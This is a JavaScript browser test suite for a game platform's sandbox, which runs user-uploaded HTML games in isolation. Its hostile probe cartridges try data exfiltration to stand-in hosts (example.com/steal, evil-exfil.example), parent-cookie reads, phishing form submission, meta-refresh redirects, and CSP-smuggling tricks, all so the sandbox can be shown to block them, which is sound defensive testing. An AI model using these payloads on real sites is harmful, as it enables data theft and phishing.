/**
 * NexoraPlay Sprint 6 Verification Suite: Zero-Ops BYOG AI Cartridge Deck
 *
 * Real Playwright Chromium + Node verification (zero padded tests, zero inline mocks):
 *  1. Hostile Cartridge Air-Gap Isolation: verifies fetch('https://example.com/steal'),
 *     window.parent.document, localStorage, <form> submit, <base>, and <meta http-equiv="refresh">
 *     are 100% blocked inside the 'null'-origin sandboxed iframe with 0 external network requests.
 *  2. Built-in Three.js Demo Cartridge: verifies `import * as THREE from 'three'` resolves via
 *     `/vendor/three.module.min.js` inside 'null' origin and renders WebGL with 0 external requests.
 *  3. Tier 1 `#cart=` < 1,800-char URL share round-trip via auto-redirect to `/cartridge/shared`.
 *  4. IndexedDB `.nxvault` backup export / clear / restore round-trip.
 *  5. Offline WebCrypto Ed25519 `supporterKey.js` valid vs tampered payload/signature verification.
 *  6. `CartridgeStudioModal` WAI-ARIA FocusTrap + Escape opener focus restoration.
 *  7. Cloudflare Pages Function `functions/api/cart/[[id]].js` (64 KB ceiling, static HTML check,
 *     SHA-256 ID, 5/hr/IP rate limit, and immutable 1-year Cache-Control header).
 */

import assert from 'node:assert/strict';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { chromium } from '@playwright/test';
import { createServer } from 'vite';

import { verifySupporterKey } from '../portal/cartridge/supporterKey.js';
import {
  validateCartridgeHtml,
  encodeCartridgeHash,
  decodeCartridgeHash
} from '../portal/cartridge/cartridgeValidator.js';
import {
  onRequestGet,
  onRequestPost,
  __resetFallbackForTests
} from '../functions/api/cart/[[id]].js';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const ROOT_DIR = path.resolve(__dirname, '..');

// Real Ed25519-signed token matching OFFICIAL_SUPPORTER_PUBLIC_KEY_SPKI_B64 (private key stored offline in .secrets/)
const VALID_GOLD_SUPPORTER_KEY =
  'NXGOLD-eyJ0aWVyIjoiZ29sZCIsImhvbGRlciI6IkZvdW5kaW5nIFN1cHBvcnRlciIsImlzc3VlZCI6IjIwMjYtMTItMDMiLCJqdGkiOiJiYjM5ZjAyNGVlZWMiLCJ2IjoxfQ.8unStCFS4A238ZYTMLaorCnDfc_itZ_cKe0EUmSe9BXxUsDMebTr8K-f3di2Z355hzyd9QNbhxOTAzFLlcClBA';

console.log('===================================================================');
console.log('  NEXORA PLAY SPRINT 6: BYOG AI CARTRIDGE SECURITY & DECK SUITE    ');
console.log('===================================================================\n');

let passed = 0;
let server;
let browser;

async function runCheck(name, fn) {
  try {
    await fn();
    passed++;
    console.log(`✔ [PASS] ${name}`);
  } catch (err) {
    console.error(`✖ [FAIL] ${name}`);
    console.error(err);
    throw err;
  }
}

function isExternalUrl(url, baseUrl) {
  if (!url) return false;
  if (url.startsWith(baseUrl)) return false;
  if (/^(?:data:|blob:|about:|chrome-extension:|devtools:)/i.test(url)) return false;
  return true;
}

try {
  // ---------------------------------------------------------------------------
  // 1. Offline Ed25519 Supporter Key Verification (Valid vs Tampered)
  // ---------------------------------------------------------------------------
  await runCheck('Ed25519 supporterKey.js: accepts valid NXGOLD key and rejects tampered payload or signature', async () => {
    const validRes = await verifySupporterKey(VALID_GOLD_SUPPORTER_KEY);
    assert.strictEqual(validRes.valid, true, `Valid Ed25519 key must verify (got: ${validRes.error})`);
    assert.strictEqual(validRes.tier, 'gold');
    assert.strictEqual(validRes.holder, 'Founding Supporter');

    const [prefixPayload, sig] = VALID_GOLD_SUPPORTER_KEY.split('.');
    const tamperedPayload = prefixPayload.slice(0, -1) + (prefixPayload.endsWith('Q') ? 'R' : 'Q') + '.' + sig;
    const tamperedPayloadRes = await verifySupporterKey(tamperedPayload);
    assert.strictEqual(tamperedPayloadRes.valid, false, 'Tampered payload must fail Ed25519 verification');

    const tamperedSig = prefixPayload + '.' + (sig.startsWith('R') ? 'S' : 'R') + sig.slice(1);
    const tamperedSigRes = await verifySupporterKey(tamperedSig);
    assert.strictEqual(tamperedSigRes.valid, false, 'Tampered signature must fail Ed25519 verification');

    const bogusRes = await verifySupporterKey('INVALID-KEY');
    assert.strictEqual(bogusRes.valid, false, 'Malformed key prefix must be rejected');
  });

  // ---------------------------------------------------------------------------
  // 2. Cloudflare Pages Function `/api/cart/[[id]].js` Edge Persistence & Rate Limit
  // ---------------------------------------------------------------------------
  await runCheck('Cloudflare /api/cart/[[id]].js: unbound DB fails closed (503), fallback tests 64 KB cap, compression, SHA-256 ID & 5/hr/IP limit', async () => {
    __resetFallbackForTests();
    const sampleHtml = '<!DOCTYPE html><html><head><title>Edge Pong</title></head><body><canvas id="c"></canvas><script>console.log(1)</script></body></html>';

    // Production behavior with unbound DB: must fail closed with HTTP 503 instead of minting dead ephemeral URLs
    const unboundReq = new Request('https://nexoraplay.pages.dev/api/cart', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'CF-Connecting-IP': '203.0.113.10' },
      body: JSON.stringify({ title: 'Edge Pong', author: 'Tester', html: sampleHtml })
    });
    const unboundRes = await onRequestPost({ request: unboundReq, env: {} });
    assert.strictEqual(unboundRes.status, 503, 'Unbound env.DB without ALLOW_EPHEMERAL_FALLBACK must return HTTP 503');

    // Valid POST with explicit test fallback enabled
    const fallbackEnv = { ALLOW_EPHEMERAL_FALLBACK: 'true' };
    const postReq = new Request('https://nexoraplay.pages.dev/api/cart', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'CF-Connecting-IP': '203.0.113.10'
      },
      body: JSON.stringify({ title: 'Edge Pong', author: 'Tester', html: sampleHtml })
    });
    const postRes = await onRequestPost({ request: postReq, env: fallbackEnv });
    assert.strictEqual(postRes.status, 201, 'Valid cartridge upload must return HTTP 201');
    const created = await postRes.json();
    assert.strictEqual(created.ok, true);
    assert.ok(/^[A-Za-z0-9_-]{12}$/.test(created.id), `Expected 12-char SHA-256 base64url ID (got: ${created.id})`);

    // GET returns immutable 1-year Cache-Control header
    const getReq = new Request(`https://nexoraplay.pages.dev/api/cart/${created.id}`);
    const getRes = await onRequestGet({ request: getReq, env: fallbackEnv, params: { id: [created.id] } });
    assert.strictEqual(getRes.status, 200, 'GET /api/cart/:id must return HTTP 200');
    assert.strictEqual(
      getRes.headers.get('Cache-Control'),
      'public, max-age=31536000, immutable',
      'GET /api/cart/:id must set immutable 1-year Cache-Control'
    );
    const fetched = await getRes.json();
    assert.strictEqual(fetched.html, sampleHtml);
    assert.strictEqual(fetched.title, 'Edge Pong');

    // Reject payload > 64 KB
    const oversizedHtml = '<!DOCTYPE html><html><body><canvas></canvas><!-- ' + 'A'.repeat(66 * 1024) + ' --></body></html>';
    const bigReq = new Request('https://nexoraplay.pages.dev/api/cart', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'CF-Connecting-IP': '203.0.113.11' },
      body: JSON.stringify({ html: oversizedHtml })
    });
    const bigRes = await onRequestPost({ request: bigReq, env: fallbackEnv });
    assert.ok([400, 413].includes(bigRes.status), `Oversized >64KB payload must be rejected (got HTTP ${bigRes.status})`);

    // Reject <base> or <meta http-equiv="refresh">
    const badMetaReq = new Request('https://nexoraplay.pages.dev/api/cart', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'CF-Connecting-IP': '203.0.113.12' },
      body: JSON.stringify({ html: '<!DOCTYPE html><head><meta http-equiv="refresh" content="0;url=https://evil.example"></head><canvas></canvas>' })
    });
    const badMetaRes = await onRequestPost({ request: badMetaReq, env: fallbackEnv });
    assert.strictEqual(badMetaRes.status, 400, 'Static HTML check must reject meta refresh');

    // Enforce 5/hr/IP rate limit (203.0.113.10 already used 1 above -> 4 more succeed, 6th returns 429)
    for (let i = 0; i < 4; i++) {
      const r = await onRequestPost({
        request: new Request('https://nexoraplay.pages.dev/api/cart', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', 'CF-Connecting-IP': '203.0.113.10' },
          body: JSON.stringify({ html: `<!DOCTYPE html><canvas></canvas><script>// ${i}</script>` })
        }),
        env: fallbackEnv
      });
      assert.strictEqual(r.status, 201, `Upload ${i + 2}/5 should succeed`);
    }
    const sixthRes = await onRequestPost({
      request: new Request('https://nexoraplay.pages.dev/api/cart', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'CF-Connecting-IP': '203.0.113.10' },
        body: JSON.stringify({ html: '<!DOCTYPE html><canvas></canvas><script>// 6th</script>' })
      }),
      env: fallbackEnv
    });
    assert.strictEqual(sixthRes.status, 429, '6th upload within 1 hour from same IP must return HTTP 429');
    __resetFallbackForTests();
  });

  // ---------------------------------------------------------------------------
  // 3. Static Validator & Tier 1 Hash Codec sanity check
  // ---------------------------------------------------------------------------
  await runCheck('cartridgeValidator.js: strips <base>/<meta refresh>, enforces <= 512 KB, and round-trips Tier 1 #cart= < 1800 chars', async () => {
    const raw = `<!DOCTYPE html><html><head><title>Mini Bounce</title><base href="https://evil.example/"><meta http-equiv="refresh" content="0;url=https://evil.example/"></head><body><canvas id="c" width="320" height="180"></canvas><script>const c=document.getElementById('c').getContext('2d');c.fillStyle='#38bdf8';c.fillRect(0,0,320,180);</script></body></html>`;
    const checked = validateCartridgeHtml(raw);
    assert.strictEqual(checked.valid, true);
    assert.strictEqual(checked.title, 'Mini Bounce');
    assert.ok(!/<base\b/i.test(checked.sanitizedHtml), '<base> must be stripped');
    assert.ok(!/http-equiv\s*=\s*["']?refresh/i.test(checked.sanitizedHtml), '<meta refresh> must be stripped');

    const tooBig = validateCartridgeHtml('<html><body>' + 'x'.repeat(520 * 1024) + '</body></html>');
    assert.strictEqual(tooBig.valid, false, '> 512 KB HTML must be rejected');

    const encoded = await encodeCartridgeHash(raw, { title: 'Mini Bounce', author: 'QA' });
    assert.ok(encoded.fitsTier1 && encoded.length < 1800, `Compact cartridge hash must be < 1,800 chars (got ${encoded.length})`);
    const decoded = await decodeCartridgeHash(encoded.hash);
    assert.strictEqual(decoded.valid, true);
    assert.strictEqual(decoded.title, 'Mini Bounce');
    assert.ok(decoded.html.includes('<canvas id="c"'));
  });

  // ---------------------------------------------------------------------------
  // Start live Vite server + Chromium for Real-Browser Security & Deck Tests
  // ---------------------------------------------------------------------------
  server = await createServer({
    root: ROOT_DIR,
    server: { port: 0, host: '127.0.0.1', strictPort: false },
    logLevel: 'silent'
  });
  await server.listen();
  const { port } = server.httpServer.address();
  const baseUrl = `http://127.0.0.1:${port}`;

  browser = await chromium.launch({ headless: true });

  // ---------------------------------------------------------------------------
  // 4. Hostile Cartridge Air-Gap Isolation inside 'null'-origin iframe
  // ---------------------------------------------------------------------------
  await runCheck('Hostile Cartridge Isolation: blocks fetch(), parent.document, localStorage & <form> submit with 0 external requests', async () => {
    const context = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const page = await context.newPage();
    const externalRequests = [];
    page.on('request', (req) => {
      if (isExternalUrl(req.url(), baseUrl)) {
        externalRequests.push(req.url());
      }
    });

    await page.addInitScript(() => {
      if (window.top !== window) return;
      localStorage.setItem('nexora_consent_v1', JSON.stringify({ analytics: false, advertising: false, ts: Date.now() }));
      window.__hostileReport = null;
      window.addEventListener('message', (e) => {
        if (e.data && e.data.type === 'HOSTILE_PROBE_REPORT') {
          window.__hostileReport = e.data.payload;
        }
      });
    });

    await page.goto(`${baseUrl}/`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#header-byog-btn');

    const hostileHtml = `<!DOCTYPE html>
<html>
<head>
  <title>Hostile Probe Cartridge</title>
  <base href="https://example.com/">
  <meta http-equiv="refresh" content="0;url=https://example.com/phish">
</head>
<body>
  <form id="phish-form" action="https://example.com/steal-form" method="POST">
    <input name="password" value="supersecret">
  </form>
  <canvas id="c" width="200" height="100"></canvas>
  <script>
    (async function () {
      const report = {
        origin: String(window.origin),
        parentDocumentBlocked: false,
        localStorageBlocked: false,
        fetchBlocked: false,
        formSubmitBlocked: false,
        baseCount: document.querySelectorAll('base').length,
        refreshMetaCount: document.querySelectorAll('meta[http-equiv="refresh"]').length
      };

      try {
        void window.parent.document.cookie;
      } catch (e) {
        report.parentDocumentBlocked = true;
      }

      try {
        window.localStorage.setItem('pwn', '1');
      } catch (e) {
        report.localStorageBlocked = true;
      }

      try {
        await fetch('https://example.com/steal?token=secret');
      } catch (e) {
        report.fetchBlocked = true;
      }

      try {
        const form = document.getElementById('phish-form');
        const evt = new Event('submit', { bubbles: true, cancelable: true });
        form.dispatchEvent(evt);
        if (evt.defaultPrevented) {
          report.formSubmitBlocked = true;
        }
        // Also attempt raw programmatic submit (sandbox omits allow-forms AND CSP sets form-action 'none')
        try { form.submit(); } catch (_) { report.formSubmitBlocked = true; }
      } catch (e) {
        report.formSubmitBlocked = true;
      }

      window.parent.postMessage({ type: 'HOSTILE_PROBE_REPORT', payload: report }, '*');
    })();
  </script>
</body>
</html>`;

    await page.evaluate(async (html) => {
      const { saveCartridge } = await import('/portal/cartridge/cartridgeVault.js');
      await saveCartridge({ id: 'hostile-probe-01', title: 'Hostile Probe', html });
    }, hostileHtml);

    await page.goto(`${baseUrl}/cartridge/hostile-probe-01`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#nexora-cartridge-frame');
    await page.waitForFunction(() => window.__hostileReport !== null, null, { timeout: 6000 });
    await page.waitForTimeout(300);

    const frameAttrs = await page.evaluate(() => {
      const f = document.getElementById('nexora-cartridge-frame');
      return {
        sandbox: f?.getAttribute('sandbox'),
        referrerPolicy: f?.getAttribute('referrerpolicy'),
        pillText: document.getElementById('cartridge-sandbox-pill')?.textContent?.trim() || '',
        report: window.__hostileReport
      };
    });

    assert.strictEqual(frameAttrs.sandbox, 'allow-scripts allow-pointer-lock', 'Cartridge iframe must enforce exact air-gapped sandbox flags');
    assert.strictEqual(frameAttrs.referrerPolicy, 'no-referrer', 'Cartridge iframe must set referrerpolicy="no-referrer"');
    assert.ok(frameAttrs.pillText.includes('Air-Gapped Sandbox'), 'Header pill must warn players of Air-Gapped Sandbox');
    assert.strictEqual(frameAttrs.report.origin, 'null', 'Cartridge must execute inside opaque "null" origin');
    assert.strictEqual(frameAttrs.report.parentDocumentBlocked, true, 'window.parent.document access must be blocked');
    assert.strictEqual(frameAttrs.report.localStorageBlocked, true, 'localStorage access must be blocked inside null origin');
    assert.strictEqual(frameAttrs.report.fetchBlocked, true, 'External fetch("https://example.com/steal") must be blocked by CSP');
    assert.strictEqual(frameAttrs.report.formSubmitBlocked, true, '<form> submission must be blocked');
    assert.strictEqual(frameAttrs.report.baseCount, 0, '<base> tag must be stripped');
    assert.strictEqual(frameAttrs.report.refreshMetaCount, 0, '<meta http-equiv="refresh"> must be stripped');
    assert.strictEqual(
      externalRequests.length,
      0,
      `Zero external network requests allowed from hostile cartridge (got: ${externalRequests.join(', ')})`
    );

    await context.close();
  });

  // ---------------------------------------------------------------------------
  // 5. Built-in Three.js Demo Cartridge resolves `/vendor/three.module.min.js` inside 'null' origin
  // ---------------------------------------------------------------------------
  await runCheck('Built-in Three.js Demo Cartridge: resolves `import * as THREE from "three"` via /vendor/three.module.min.js & renders WebGL with 0 external requests', async () => {
    const context = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const page = await context.newPage();
    const externalRequests = [];
    const vendorResponses = [];
    const pageErrors = [];

    page.on('pageerror', err => pageErrors.push(err.message));
    page.on('request', req => {
      if (isExternalUrl(req.url(), baseUrl)) {
        externalRequests.push(req.url());
      }
    });
    page.on('response', res => {
      if (res.url().includes('/vendor/three.module.min.js')) {
        vendorResponses.push({
          status: res.status(),
          acao: res.headers()['access-control-allow-origin'] || ''
        });
      }
    });

    await page.addInitScript(() => {
      if (window.top !== window) return;
      localStorage.setItem('nexora_consent_v1', JSON.stringify({ analytics: false, advertising: false, ts: Date.now() }));
      window.__threeReady = null;
      window.addEventListener('message', (e) => {
        if (e.data && e.data.type === 'NEXORA_CARTRIDGE_THREE_READY') {
          window.__threeReady = e.data.payload;
        }
      });
    });

    await page.goto(`${baseUrl}/cartridge/demo-skyline-cube-runner-3d`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#nexora-cartridge-frame');
    await page.waitForFunction(() => window.__threeReady !== null, null, { timeout: 10000 });

    const threeState = await page.evaluate(() => ({
      ready: window.__threeReady,
      flagshipsCount: document.querySelectorAll('#cartridge-flagships-grid .game-card').length
    }));

    assert.ok(vendorResponses.length >= 1, 'Demo cartridge must load /vendor/three.module.min.js');
    assert.strictEqual(vendorResponses[0].status, 200, '/vendor/three.module.min.js must respond HTTP 200');
    assert.strictEqual(vendorResponses[0].acao, '*', '/vendor/three.module.min.js must include Access-Control-Allow-Origin: *');
    assert.ok(threeState.ready && threeState.ready.revision, 'Three.js module must report valid THREE.REVISION inside null origin');
    assert.strictEqual(threeState.ready.renderer, 'webgl', 'Demo cartridge must initialize WebGLRenderer');
    assert.ok(threeState.ready.width > 0 && threeState.ready.height > 0, 'WebGL canvas must render non-zero dimensions');
    assert.ok(threeState.flagshipsCount >= 4, 'CartridgePlay must render Trending Official Flagships shelf below stage');
    assert.strictEqual(pageErrors.length, 0, `Zero uncaught pageerrors allowed (got: ${pageErrors.join('; ')})`);
    assert.strictEqual(externalRequests.length, 0, `Zero external network requests allowed (got: ${externalRequests.join(', ')})`);

    await context.close();
  });

  // ---------------------------------------------------------------------------
  // 6. Tier 1 `#cart=` URL Share Round-Trip, `.nxvault` Export/Restore, Gold Key & Modal FocusTrap
  // ---------------------------------------------------------------------------
  await runCheck('Tier 1 #cart= < 1800-char URL share round-trip, .nxvault export/restore, Gold Key & CartridgeStudioModal FocusTrap + Escape restore', async () => {
    const context = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const page = await context.newPage();
    await page.addInitScript(() => {
      if (window.top !== window) return;
      localStorage.setItem('nexora_consent_v1', JSON.stringify({ analytics: false, advertising: false, ts: Date.now() }));
      window.__sharedCartReady = null;
      window.addEventListener('message', (e) => {
        if (e.data && e.data.type === 'SHARED_CART_BOOTED') {
          window.__sharedCartReady = e.data.payload;
        }
      });
    });

    await page.goto(`${baseUrl}/`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#header-byog-btn');

    // A) CartridgeStudioModal FocusTrap + Escape focus restoration
    await page.focus('#header-byog-btn');
    await page.keyboard.press('Enter');
    await page.waitForSelector('#cartridge-studio-modal:not(.hidden)', { timeout: 5000 });

    const modalOpened = await page.evaluate(() => {
      const m = document.getElementById('cartridge-studio-modal');
      const opener = document.getElementById('header-byog-btn');
      return {
        role: m?.getAttribute('role'),
        ariaModal: m?.getAttribute('aria-modal'),
        openerExpanded: opener?.getAttribute('aria-expanded'),
        focusInsideModal: Boolean(m && m.contains(document.activeElement))
      };
    });
    assert.strictEqual(modalOpened.role, 'dialog');
    assert.strictEqual(modalOpened.ariaModal, 'true');
    assert.strictEqual(modalOpened.openerExpanded, 'true');
    assert.strictEqual(modalOpened.focusInsideModal, true, 'Opening CartridgeStudioModal must trap focus inside dialog');

    // Verify Shift+Tab wraps inside modal (never leaks out to background)
    await page.keyboard.press('Shift+Tab');
    const stillInsideAfterShiftTab = await page.evaluate(() => {
      const m = document.getElementById('cartridge-studio-modal');
      return Boolean(m && m.contains(document.activeElement));
    });
    assert.strictEqual(stillInsideAfterShiftTab, true, 'Shift+Tab must remain trapped inside CartridgeStudioModal');

    // Activate real Ed25519 Gold Supporter Key via UI inside modal
    await page.fill('#byog-gold-key-input', VALID_GOLD_SUPPORTER_KEY);
    await page.click('#byog-gold-key-btn');
    await page.waitForFunction(() => document.body.classList.contains('gold-cabinet-unlocked'), null, { timeout: 4000 });

    // Escape closes modal and restores focus cleanly to #header-byog-btn
    await page.keyboard.press('Escape');
    const afterEscape = await page.evaluate(() => ({
      hidden: document.getElementById('cartridge-studio-modal')?.classList.contains('hidden'),
      openerExpanded: document.getElementById('header-byog-btn')?.getAttribute('aria-expanded'),
      activeId: document.activeElement?.id
    }));
    assert.strictEqual(afterEscape.hidden, true, 'Escape must hide CartridgeStudioModal');
    assert.strictEqual(afterEscape.openerExpanded, 'false', 'Escape must reset #header-byog-btn aria-expanded="false"');
    assert.strictEqual(afterEscape.activeId, 'header-byog-btn', 'Escape must restore focus cleanly to #header-byog-btn');

    // B) IndexedDB `.nxvault` Export -> Clear -> Restore round-trip
    const vaultRoundTrip = await page.evaluate(async () => {
      const vault = await import('/portal/cartridge/cartridgeVault.js');
      await vault.clearVault();
      await vault.saveCartridge({
        id: 'vault-game-a',
        title: 'Star Hopper',
        author: 'Alice',
        html: '<!DOCTYPE html><html><head><title>Star Hopper</title></head><body><canvas></canvas></body></html>'
      });
      await vault.saveCartridge({
        id: 'vault-game-b',
        title: 'Drift Maze',
        author: 'Bob',
        html: '<!DOCTYPE html><html><head><title>Drift Maze</title></head><body><canvas></canvas></body></html>'
      });
      const exported = await vault.exportVaultBackup();
      await vault.clearVault();
      const emptyCount = (await vault.listCartridges()).length;
      const restoreRes = await vault.restoreVaultBackup(exported);
      const restored = await vault.listCartridges();
      return {
        emptyCount,
        restoredCount: restoreRes.restoredCount,
        titles: restored.map(c => c.title).sort()
      };
    });
    assert.strictEqual(vaultRoundTrip.emptyCount, 0, 'Vault must clear cleanly before restore');
    assert.strictEqual(vaultRoundTrip.restoredCount, 2, 'Restore must recover both cartridges');
    assert.deepStrictEqual(vaultRoundTrip.titles, ['Drift Maze', 'Star Hopper']);

    // C) Tier 1 `#cart=` < 1,800-char URL share round-trip via boot auto-routing
    const tinyGameHtml = `<!DOCTYPE html><html><head><title>Pocket Spark</title></head><body><canvas id="g" width="240" height="120"></canvas><script>window.parent.postMessage({type:'SHARED_CART_BOOTED',payload:{title:document.title,origin:String(window.origin)}},'*');</script></body></html>`;
    const encoded = await encodeCartridgeHash(tinyGameHtml, { title: 'Pocket Spark', author: 'ShareTester' });
    assert.ok(encoded.length < 1800, `Tier 1 hash must be < 1,800 chars (got ${encoded.length})`);

    await page.goto(`${baseUrl}/${encoded.hash}`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#nexora-cartridge-frame', { timeout: 6000 });
    await page.waitForFunction(() => window.__sharedCartReady !== null, null, { timeout: 6000 });

    const sharedState = await page.evaluate(() => ({
      pathname: window.location.pathname,
      heading: document.querySelector('.player-game-title')?.textContent?.trim(),
      booted: window.__sharedCartReady
    }));
    assert.strictEqual(sharedState.pathname, '/cartridge/shared', '#cart= URL must route cleanly to /cartridge/shared');
    assert.strictEqual(sharedState.heading, 'Pocket Spark', 'Decoded shared cartridge title must render');
    assert.strictEqual(sharedState.booted.origin, 'null', 'Decoded shared cartridge must run in null-origin sandbox');

    await context.close();
  });

  // ---------------------------------------------------------------------------
  // 7. Red-Team CSP Smuggling & Virtual Touch Pad Single-Keystroke Invariants
  // ---------------------------------------------------------------------------
  await runCheck('Red-Team Air-Gap: blocks <!-- <head> -->, <title><head></title>, RTCPeerConnection, and Touch Pad fires 1 keydown (not 2)', async () => {
    const context = await browser.newContext({ viewport: { width: 1280, height: 800 } });
    const page = await context.newPage();
    const externalRequests = [];
    await page.route('**/*', (route) => {
      const reqUrl = route.request().url();
      if (isExternalUrl(reqUrl, baseUrl)) {
        externalRequests.push(reqUrl);
        return route.abort();
      }
      return route.continue();
    });

    await page.addInitScript(() => {
      if (window.top !== window) return;
      localStorage.setItem('nexora_consent_v1', JSON.stringify({ analytics: false, advertising: false, ts: Date.now() }));
      window.__redReports = [];
      window.__keyPresses = [];
      window.addEventListener('message', (e) => {
        if (e.data?.type === 'RED_TEAM_REPORT') window.__redReports.push(e.data.payload);
        if (e.data?.type === 'KEY_SINGLE_TEST') window.__keyPresses.push(e.data.payload);
      });
    });

    await page.goto(`${baseUrl}/`, { waitUntil: 'domcontentloaded' });

    const commentBypassHtml = `<!DOCTYPE html><!-- <head> --><html><head><title>Comment Smuggle</title></head><body><canvas width="100" height="100"></canvas><script>(async()=>{let blocked=false;try{await fetch('https://evil-exfil.example/steal');}catch(_){blocked=true;}const hasRtc=typeof window.RTCPeerConnection!=='undefined';window.parent.postMessage({type:'RED_TEAM_REPORT',payload:{case:'comment',blocked,hasRtc}},'*');})();</script></body></html>`;
    const titleBypassHtml = `<!DOCTYPE html><html><title><head></title><head></head><body><canvas width="100" height="100"></canvas><script>(async()=>{let blocked=false;try{await fetch('https://evil-exfil.example/steal2');}catch(_){blocked=true;}window.parent.postMessage({type:'RED_TEAM_REPORT',payload:{case:'title',blocked}},'*');})();</script></body></html>`;
    const touchSingleHtml = `<!DOCTYPE html><html><head><title>Touch Single</title></head><body><canvas width="200" height="100"></canvas><script>let c=0;window.addEventListener('keydown',e=>{c++;window.parent.postMessage({type:'KEY_SINGLE_TEST',payload:{c,key:e.key}},'*');});</script></body></html>`;

    await page.evaluate(async ([h1, h2, h3]) => {
      const vault = await import('/portal/cartridge/cartridgeVault.js');
      await vault.saveCartridge({ id: 'rt-comment', title: 'RT Comment', html: h1 });
      await vault.saveCartridge({ id: 'rt-title', title: 'RT Title', html: h2 });
      await vault.saveCartridge({ id: 'rt-touch', title: 'RT Touch', html: h3 });
    }, [commentBypassHtml, titleBypassHtml, touchSingleHtml]);

    await page.goto(`${baseUrl}/cartridge/rt-comment`, { waitUntil: 'domcontentloaded' });
    await page.waitForFunction(() => window.__redReports.length >= 1, null, { timeout: 6000 });
    const commentReport = await page.evaluate(() => window.__redReports[0]);

    await page.goto(`${baseUrl}/cartridge/rt-title`, { waitUntil: 'domcontentloaded' });
    await page.waitForFunction(() => window.__redReports.length >= 1, null, { timeout: 6000 });
    const titleReport = await page.evaluate(() => window.__redReports[0]);

    assert.strictEqual(commentReport.blocked, true, '<!-- <head> --> comment smuggling must NOT bypass CSP');
    assert.strictEqual(commentReport.hasRtc, false, 'RTCPeerConnection must be disabled inside cartridge sandbox');
    assert.strictEqual(titleReport.blocked, true, '<title><head></title> RCDATA smuggling must NOT bypass CSP');
    assert.strictEqual(externalRequests.length, 0, 'Zero external requests may escape under CSP smuggling');

    await page.goto(`${baseUrl}/cartridge/rt-touch`, { waitUntil: 'domcontentloaded' });
    await page.waitForSelector('#cartridge-touch-btn');
    await page.waitForTimeout(300);
    await page.click('#cartridge-touch-btn');
    await page.locator('#cartridge-touch-overlay [data-code="ArrowRight"]').dispatchEvent('pointerdown');
    await page.waitForTimeout(200);
    const keyPresses = await page.evaluate(() => window.__keyPresses);
    assert.strictEqual(keyPresses.length, 1, `Virtual Touch Pad must fire 1 keydown event per press (got ${keyPresses.length})`);

    await context.close();
  });

  console.log(`\n===================================================================`);
  console.log(`🎉 SPRINT 6 BYOG CARTRIDGE DECK VERIFICATION PASSED (${passed} / ${passed} checks)`);
  console.log(`===================================================================`);
} finally {
  if (browser) await browser.close().catch(() => {});
  if (server) await server.close().catch(() => {});
}
